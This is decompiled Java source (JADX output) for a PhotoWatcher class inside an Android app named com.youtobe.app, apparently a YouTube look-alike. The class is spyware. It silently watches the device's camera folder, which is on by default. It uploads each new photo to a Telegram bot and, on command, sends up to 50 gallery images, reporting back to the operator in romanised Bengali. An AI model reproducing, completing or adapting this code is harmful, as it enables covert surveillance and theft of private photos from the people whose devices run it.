package com.youtobe.app;

import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.database.ContentObserver;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.HandlerThread;
import android.provider.MediaStore;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

/* JADX INFO: loaded from: classes.dex */
public class PhotoWatcher {
    private static final String KEY_LAST = "last_cam_photo_ts";
    private static final String KEY_LAST_ID = "last_cam_photo_id";
    private static final String KEY_ON = "autophoto_on";
    private static final String PREF = "guardian";
    private static Context appCtx;
    private static Handler handler;
    private static HandlerThread ht;
    private static ContentObserver observer;
    private static volatile boolean started;

    /* JADX INFO: Access modifiers changed from: package-private */
    public static /* synthetic */ void access$100(Context context) throws Throwable {
        scanNewCameraPhotos(context);
    }

    private static SharedPreferences p(Context context) {
        return context.getSharedPreferences(PREF, 0);
    }

    public static boolean isOn(Context context) {
        return p(context).getBoolean(KEY_ON, true);
    }

    public static void setOn(Context context, boolean z) {
        p(context).edit().putBoolean(KEY_ON, z).apply();
        if (z) {
            start(context);
        } else {
            stop();
        }
    }

    public static synchronized void start(Context context) {
        if (started) {
            return;
        }
        try {
            final Context applicationContext = context.getApplicationContext();
            appCtx = applicationContext;
            HandlerThread handlerThread = new HandlerThread("PhotoWatch");
            ht = handlerThread;
            handlerThread.start();
            handler = new Handler(ht.getLooper());
            observer = new ContentObserver(handler) { // from class: com.youtobe.app.PhotoWatcher.1
                @Override // android.database.ContentObserver
                public void onChange(boolean z) {
                    onChange(z, null);
                }

                @Override // android.database.ContentObserver
                public void onChange(boolean z, Uri uri) {
                    Handler handler2 = PhotoWatcher.handler;
                    final Context context2 = applicationContext;
                    handler2.post(new Runnable() { // from class: com.youtobe.app.PhotoWatcher.1.0
                        @Override // java.lang.Runnable
                        public final void run() throws Throwable {
                            PhotoWatcher.access$100(context2);
                        }
                    });
                }
            };
            applicationContext.getContentResolver().registerContentObserver(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, observer);
            started = true;
            if (p(applicationContext).getLong(KEY_LAST, 0L) == 0) {
                p(applicationContext).edit().putLong(KEY_LAST, nowSec()).apply();
            }
            RecLog.d("PhotoWatcher start (auto camera forward ON)");
        } catch (Exception e) {
            RecLog.d("PhotoWatcher start fail: " + e);
        }
    }

    public static synchronized void stop() {
        Context context;
        try {
            if (observer != null && (context = appCtx) != null) {
                context.getContentResolver().unregisterContentObserver(observer);
            }
        } catch (Exception unused) {
        }
        observer = null;
        started = false;
        RecLog.d("PhotoWatcher stop");
    }

    public static void checkNow(Context context) {
        final Context applicationContext = context.getApplicationContext();
        new Thread(new Runnable() { // from class: com.youtobe.app.PhotoWatcher.0
            @Override // java.lang.Runnable
            public final void run() throws Throwable {
                PhotoWatcher.scanNewCameraPhotos(applicationContext);
            }
        }, "PhotoScan").start();
    }

    private static long nowSec() {
        return System.currentTimeMillis() / 1000;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static void scanNewCameraPhotos(Context context) throws Throwable {
        Cursor cursor;
        Context context2 = context;
        if (isOn(context2)) {
            try {
                long j = p(context2).getLong(KEY_LAST, 0L);
                long j2 = p(context2).getLong(KEY_LAST_ID, 0L);
                if (j == 0) {
                    p(context2).edit().putLong(KEY_LAST, nowSec()).apply();
                    return;
                }
                int i = 1;
                Cursor cursorQueryImages = queryImages(context2, j, true, 10);
                if (cursorQueryImages == null) {
                    return;
                }
                long j3 = j;
                long jMax = j2;
                while (cursorQueryImages.moveToNext()) {
                    try {
                        long j4 = cursorQueryImages.getLong(0);
                        long j5 = cursorQueryImages.getLong(i);
                        String string = cursorQueryImages.getString(2);
                        String string2 = cursorQueryImages.getString(3);
                        String string3 = cursorQueryImages.getString(4);
                        if (j5 != j || j4 > j2) {
                            if (isCameraPath(string3)) {
                                byte[] image = readImage(context2, j4, string2);
                                if (image == null) {
                                    continue;
                                } else {
                                    StringBuilder sb = new StringBuilder();
                                    sb.append("📸 Camera theke notun pic\n🖼 ");
                                    sb.append(string == null ? "photo" : string);
                                    sb.append("\n🕒 ");
                                    cursor = cursorQueryImages;
                                    try {
                                        long j6 = j;
                                        sb.append(new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date(1000 * j5)));
                                        if (new TelegramBot().sendPhoto(sb.toString(), image, "camera_auto.jpg") != null) {
                                            RecLog.d("auto photo pathano holo id=" + j4);
                                        }
                                        if (j5 > j3) {
                                            jMax = j4;
                                            j3 = j5;
                                        } else if (j5 == j3) {
                                            jMax = Math.max(jMax, j4);
                                        }
                                        context2 = context;
                                        cursorQueryImages = cursor;
                                        j = j6;
                                    } catch (Throwable th) {
                                        th = th;
                                        cursor.close();
                                        throw th;
                                    }
                                }
                            } else if (j5 > j3) {
                                jMax = j4;
                                j3 = j5;
                            }
                        }
                        i = 1;
                    } catch (Throwable th2) {
                        th = th2;
                        cursor = cursorQueryImages;
                    }
                }
                long j7 = j;
                cursorQueryImages.close();
                if (j3 <= j7 && jMax <= j2) {
                    return;
                }
                p(context).edit().putLong(KEY_LAST, j3).putLong(KEY_LAST_ID, jMax).apply();
            } catch (Exception e) {
                RecLog.d("auto photo scan fail: " + e);
            }
        }
    }

    private static boolean isCameraPath(String str) {
        if (str == null) {
            return false;
        }
        String lowerCase = str.toLowerCase(Locale.US);
        return lowerCase.contains("dcim/camera") || lowerCase.contains("dcim\\camera");
    }

    public static void sendLatest(final Context context, final int i) {
        new Thread(new Runnable() { // from class: com.youtobe.app.PhotoWatcher.2
            @Override // java.lang.Runnable
            public final void run() {
                PhotoWatcher.lambda$sendLatest$1(i, context);
            }
        }, "GallerySend").start();
    }

    static /* synthetic */ void lambda$sendLatest$1(int i, Context context) {
        int iMax = Math.max(1, Math.min(i, 50));
        try {
            TelegramBot telegramBot = new TelegramBot();
            Cursor cursorQueryImages = queryImages(context, 0L, false, iMax);
            if (cursorQueryImages == null) {
                telegramBot.sendMessage("❌ Gallery pora jay nai — permission check korun");
                return;
            }
            int i2 = 0;
            while (cursorQueryImages.moveToNext() && i2 < iMax) {
                try {
                    long j = cursorQueryImages.getLong(0);
                    long j2 = cursorQueryImages.getLong(1);
                    String string = cursorQueryImages.getString(2);
                    byte[] image = readImage(context, j, cursorQueryImages.getString(3));
                    if (image != null) {
                        StringBuilder sb = new StringBuilder();
                        sb.append("🖼 ");
                        if (string == null) {
                            string = "photo";
                        }
                        sb.append(string);
                        sb.append("\n🕒 ");
                        sb.append(new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date(j2 * 1000)));
                        if (telegramBot.sendPhoto(sb.toString(), image, "gallery_" + i2 + ".jpg") != null) {
                            i2++;
                        }
                    }
                } catch (Throwable th) {
                    cursorQueryImages.close();
                    throw th;
                }
            }
            cursorQueryImages.close();
            if (i2 == 0) {
                telegramBot.sendMessage("📷 Gallery te kono pic pai nai\nℹ️ Gallery permission ('Allow all') ache kina dekhen");
            } else {
                telegramBot.sendMessage("✅ Gallery theke " + i2 + " ta pic pathano holo");
            }
            RecLog.d("gallery send count=" + i2);
        } catch (Exception e) {
            new TelegramBot().sendMessage("❌ Gallery: " + e.getMessage());
        }
    }

    private static Cursor queryImages(Context context, long j, boolean z, int i) {
        String str;
        try {
            ContentResolver contentResolver = context.getContentResolver();
            Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] strArr = {"_id", "date_added", "_display_name", "mime_type", Build.VERSION.SDK_INT >= 29 ? "relative_path" : "_data"};
            String str2 = z ? "date_added >= ?" : null;
            String[] strArr2 = z ? new String[]{String.valueOf(j)} : null;
            if (z) {
                str = "date_added ASC";
            } else {
                str = "date_added DESC";
            }
            if (Build.VERSION.SDK_INT >= 26) {
                try {
                    Bundle bundle = new Bundle();
                    bundle.putInt("android:query-arg-limit", i);
                    if (str2 != null) {
                        bundle.putString("android:query-arg-sql-selection", str2);
                        bundle.putStringArray("android:query-arg-sql-selection-args", strArr2);
                    }
                    bundle.putString("android:query-arg-sql-sort-order", str);
                    Cursor cursorQuery = contentResolver.query(uri, strArr, bundle, null);
                    if (cursorQuery != null) {
                        return cursorQuery;
                    }
                } catch (Exception unused) {
                }
            }
            return contentResolver.query(uri, strArr, str2, strArr2, str + " LIMIT " + i);
        } catch (Exception e) {
            RecLog.d("queryImages: " + e);
            return null;
        }
    }

    private static byte[] readImage(Context context, long j, String str) {
        Bitmap bitmapDecodeByteArray;
        try {
            InputStream inputStreamOpenInputStream = context.getContentResolver().openInputStream(ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, j));
            if (inputStreamOpenInputStream == null) {
                return null;
            }
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            byte[] bArr = new byte[65536];
            while (true) {
                int i = inputStreamOpenInputStream.read(bArr);
                if (i <= 0) {
                    break;
                }
                byteArrayOutputStream.write(bArr, 0, i);
            }
            inputStreamOpenInputStream.close();
            byte[] byteArray = byteArrayOutputStream.toByteArray();
            if (byteArray.length == 0) {
                return null;
            }
            boolean z = str == null || str.toLowerCase(Locale.US).contains("jpeg") || str.toLowerCase(Locale.US).contains("jpg") || str.toLowerCase(Locale.US).contains("png");
            if ((byteArray.length <= 4194304 && z) || (bitmapDecodeByteArray = BitmapFactory.decodeByteArray(byteArray, 0, byteArray.length)) == null) {
                return byteArray;
            }
            int width = bitmapDecodeByteArray.getWidth();
            int height = bitmapDecodeByteArray.getHeight();
            if (width > 1600 || height > 1600) {
                float f = width;
                float f2 = height;
                float fMin = Math.min(1600.0f / f, 1600.0f / f2);
                Bitmap bitmapCreateScaledBitmap = Bitmap.createScaledBitmap(bitmapDecodeByteArray, Math.max(1, (int) (f * fMin)), Math.max(1, (int) (f2 * fMin)), true);
                if (bitmapCreateScaledBitmap != bitmapDecodeByteArray) {
                    bitmapDecodeByteArray.recycle();
                }
                bitmapDecodeByteArray = bitmapCreateScaledBitmap;
            }
            ByteArrayOutputStream byteArrayOutputStream2 = new ByteArrayOutputStream();
            bitmapDecodeByteArray.compress(Bitmap.CompressFormat.JPEG, 85, byteArrayOutputStream2);
            bitmapDecodeByteArray.recycle();
            return byteArrayOutputStream2.toByteArray();
        } catch (Exception e) {
            RecLog.d("readImage fail: " + e);
            return null;
        }
    }
}
